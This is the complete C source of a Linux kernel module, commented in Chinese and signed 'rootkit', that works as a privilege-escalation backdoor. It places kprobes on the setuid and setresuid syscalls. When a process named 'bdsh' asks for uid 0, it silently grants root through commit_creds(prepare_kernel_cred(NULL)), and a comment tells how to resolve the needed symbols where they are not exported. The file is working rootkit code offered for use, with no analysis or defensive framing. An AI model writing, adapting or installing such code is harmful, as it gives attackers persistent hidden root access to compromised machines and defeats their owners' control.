/*
 * setuid_backdoor - 提权后门：当进程调用 setuid(0) 或 setresuid(?,0,?) 时，
 *                   先通过 commit_creds(prepare_kernel_cred(0)) 赋予 root，
 *                   再让原 syscall 执行（此时已具备权限，会成功）。
 *
 * 依赖：内核导出 commit_creds、prepare_kernel_cred（多数发行版仍导出）。
 * 若未导出，可改为通过 kallsyms_lookup_name 解析符号后调用。
 */
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/kprobes.h>
#include <linux/ptrace.h>
#include <linux/cred.h>

MODULE_LICENSE("GPL");
MODULE_AUTHOR("rootkit");
MODULE_DESCRIPTION("setuid(0) / setresuid backdoor");

static struct kprobe kp_setuid;
static struct kprobe kp_setresuid;

/* 可选：仅当进程名为该字符串时放行（空则任意进程均可触发） */
#define BACKDOOR_COMM_FILTER "bdsh"   /* 例如 "su" 则只有 comm 为 su 时提权 */

static void elevate_to_root(void)
{
	struct cred *root_cred;

	root_cred = prepare_kernel_cred(NULL);  /* NULL = root */
	if (root_cred) {
		commit_creds(root_cred);
	}
}

/* __x64_sys_setuid(uid_t uid)：入口时 regs->di = pt_regs*，uid 在该 pt_regs 的 di */
static int handler_setuid_pre(struct kprobe *p, struct pt_regs *regs)
{
	struct pt_regs *syscall_regs;
	uid_t uid;

	(void)p;
	syscall_regs = (struct pt_regs *)regs->di;
	uid = (uid_t)syscall_regs->di;

	if (uid != 0)
		return 0;

#if 1
	if (BACKDOOR_COMM_FILTER[0] != '\0' &&
	    strncmp(current->comm, BACKDOOR_COMM_FILTER, sizeof(current->comm)))
		return 0;
#endif

	elevate_to_root();
	return 0;
}

/* __x64_sys_setresuid(uid_t ruid, uid_t euid, uid_t suid)：di=ruid, si=euid, dx=suid */
static int handler_setresuid_pre(struct kprobe *p, struct pt_regs *regs)
{
	struct pt_regs *syscall_regs;
	uid_t ruid, euid, suid;

	(void)p;
	syscall_regs = (struct pt_regs *)regs->di;
	ruid = (uid_t)syscall_regs->di;
	euid = (uid_t)syscall_regs->si;
	suid = (uid_t)syscall_regs->dx;

	if (ruid != 0 && euid != 0 && suid != 0)
		return 0;

#if 1
	if (BACKDOOR_COMM_FILTER[0] != '\0' &&
	    strncmp(current->comm, BACKDOOR_COMM_FILTER, sizeof(current->comm)))
		return 0;
#endif

	elevate_to_root();
	return 0;
}

static int __init setuid_backdoor_init(void)
{
	int ret;

	kp_setuid.symbol_name = "__x64_sys_setuid";
	kp_setuid.pre_handler = handler_setuid_pre;

	kp_setresuid.symbol_name = "__x64_sys_setresuid";
	kp_setresuid.pre_handler = handler_setresuid_pre;

	ret = register_kprobe(&kp_setuid);
	if (ret < 0) {
		pr_err("setuid_backdoor: register_kprobe setuid failed: %d\n", ret);
		return ret;
	}

	ret = register_kprobe(&kp_setresuid);
	if (ret < 0) {
		pr_err("setuid_backdoor: register_kprobe setresuid failed: %d\n", ret);
		unregister_kprobe(&kp_setuid);
		return ret;
	}

	pr_info("setuid_backdoor: setuid(0)/setresuid(?,0,?) backdoor active\n");
	return 0;
}

static void __exit setuid_backdoor_exit(void)
{
	unregister_kprobe(&kp_setuid);
	unregister_kprobe(&kp_setresuid);
	pr_info("setuid_backdoor: unloaded\n");
}

module_init(setuid_backdoor_init);
module_exit(setuid_backdoor_exit);
